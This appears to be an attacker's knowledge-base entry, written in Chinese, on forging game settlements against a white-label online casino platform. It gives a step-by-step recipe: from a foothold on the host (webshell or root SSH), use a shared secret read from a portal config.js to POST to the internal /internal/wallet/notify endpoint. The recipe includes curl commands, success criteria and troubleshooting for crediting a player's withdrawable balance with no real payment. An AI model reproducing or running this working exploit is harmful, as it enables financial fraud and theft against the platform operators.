# 平台内部钱包 /internal/wallet/notify：共享密钥伪造游戏结算 → 玩家钱包真实入账

适用：BigBang/Inout 系白标（平台侧 Next.js `/api/v1` 钱包 + 游戏侧 Laravel `VanguardLTE` 门户）。
同一平台在同一主机上并存两条注资入口，先确认自己踩的是哪条：

| | A（本条目） | B（KB id=1244） |
|---|---|---|
| 入口 | `POST http://127.0.0.1/internal/wallet/notify` | `POST https://<brand>/api/callbacks/v1/<brand>/<token>/balance` |
| 前置 | 主机回环立足点 + 硬编码共享密钥 | operator `keygen` + 回调源 IP 白名单 |
| 签名 | **平台自动**用玩家 `w_apis` 的 keygen 完成三层 HMAC | 攻击者自己生成三层 HMAC |
| 门槛 | 低（不需要 keygen） | 需已控游戏侧主机 |

## 1. 根因与调用链

```
攻击者（目标主机 127.0.0.1）                       平台内部钱包服务
POST /internal/wallet/notify                    X-Wallet-Secret == INTERNAL_WALLET_SECRET ?
  Header: X-Wallet-Secret: <共享密钥>      --->   ├─ 是：不校验 delta 是否有真实下注/支付
  Body:   user_id, delta, type=round             ├─ 用该玩家 w_apis 行 keygen 生成三层 HMAC
                                                 └─ 推送 operator 钱包 → 主站改 balance/withdrawable
                                              返回 {"ok":true,"balance":"<结算后>","rejected":false}
```

- 鉴权只有共享密钥一个因子，且该常量以 `RISK_INTERNAL_SECRET` 明文出现在门户前端 `config.js`。
- 服务只监听 `127.0.0.1`（外部不可直连），Host 头由反代按租户分流。
- 通过鉴权后**无业务校验**：不查是否真有充值、不查 `round_id` 是否有先前 `bet`。
- `type=round` 是「自包含整局结算」：一次给出整局净额，平台直接按 `delta` 入账。
- `type=win` 是「补单」语义：无同 `round_id` 的先前 `bet` 时 **HTTP 200 但余额不变**（静默忽略）。

## 2. 前置条件

1. 目标主机上有执行入口（www webshell / root SSH），能在本机访问 `127.0.0.1`。
2. 共享密钥：门户 `config.js` 里的 `RISK_INTERNAL_SECRET`（= 平台侧 `INTERNAL_WALLET_SECRET`）。
   换目标/换版本时重新 grep，别用旧值。
3. 目标玩家满足：`first_name='API'`，且其 shop 存在带 `balance_change_endpoint` 的 `w_apis` 行
   （本条实测用 user_id 1087493 / shop 1482 / w_apis 1000569）。

## 3. 复现

Host 头必须是该 brand 主域（反代靠它选租户）。

### 3.1 读基线（只读）

```bash
curl -s -X POST http://127.0.0.1/internal/wallet/balance \
  -H 'Host: <BRAND_DOMAIN>' \
  -H 'X-Wallet-Secret: <REDACTED>' \
  -H 'Content-Type: application/json' \
  -d '{"user_id":<PLAYER_ID>}'
# {"ok":true,"balance":28.35,"source":"operator"}
```

### 3.2 入账

```bash
curl -s -X POST http://127.0.0.1/internal/wallet/notify \
  -H 'Host: <BRAND_DOMAIN>' \
  -H 'X-Wallet-Secret: <REDACTED>' \
  -H 'Content-Type: application/json' \
  -d '{"user_id":<PLAYER_ID>,"delta":1.37,"game":"GravityPlinko","category":"Iconic21",
       "round_id":"<UNIQUE_ROUND_ID>","type":"round","round_end":true,"mirror":true}'
# {"ok":true,"balance":"29.72","rejected":false,"status":null}
```

`round_id` 每次更换（`<tx>-round-<ts>` 形式），避免幂等/去重。

### 3.3 主站回读（只读，证明真入账）

```bash
curl -s 'https://<BRAND_DOMAIN>/api/v1/wallet/balances' \
  -H 'Cookie: <PLAYER_SESSION>' \
  -H 'Origin: https://<BRAND_DOMAIN>' -H 'Referer: https://<BRAND_DOMAIN>/'
# {"currency":"USD","real":"29.72","bonus":"0.00","withdrawable":"29.72",
#  "activeMode":"real","updatedAt":"2026-11-10T13:18:25.430Z"}
```

建议再补两处对账：`/internal/wallet/balance` 复读、MySQL `w_users.mirror`。

## 4. 判据

- 步 3.2 返回 `balance` = 步 3.1 前值 + `delta`，且 `rejected=false`。
- 主站 `real` 与 `withdrawable` 同步**精确**增长 `delta`，`updatedAt` 变化，`bonus` 不动。
- 三处（内部接口 / 主站 API / `w_users.mirror`）数值一致，且全程零真实支付/下注。
- 负对照：`type=win` + 正 delta 应为 200 且余额不变 —— 若 `win` 也入账，说明该版本语义不同，另记。

## 5. 失败常见原因

- **401/403**：`X-Wallet-Secret` 与门户 `config.js` 现值不一致（配置轮换）；或 Host 头不是该 brand（反代 404 / 落到别的租户）。
- **连接拒绝**：服务只绑 `127.0.0.1`，必须目标主机本机发；从外部打 `<IP>:<port>` 永远不通。
- **`{"ok":true}` 但主站余额不变**：`delta<=0`；或玩家不满足 `first_name='API'` / 无 `w_apis` 绑定 → 平台无 keygen 可签，推送被放弃（看 `rejected`/`status` 字段）。
- **`type=win` 不入账**：语义要求同 `round_id` 已有 bet。改 `type=round` + `round_end=true`。
- **平台返回成功但主站没变**：operator 回调被拒（keygen 与 endpoint 不在同一 `w_apis` 行 / shop id 不对 / 源 IP 不在白名单），查平台日志与主站 `/api/callbacks/...` 响应码。
- **重复 round_id 被去重**：每次换唯一值。

## 6. 边界（如实记录）

- 本条证明的是**站内可提现余额**被无成本注入（28.35 → 29.72，精确 +1.37）。
- 只做正 delta 入账；**未**调用负 delta、**未**创建 payout、**未**实测提现下发。
- 需要目标主机回环立足点，不是纯匿名远程漏洞。
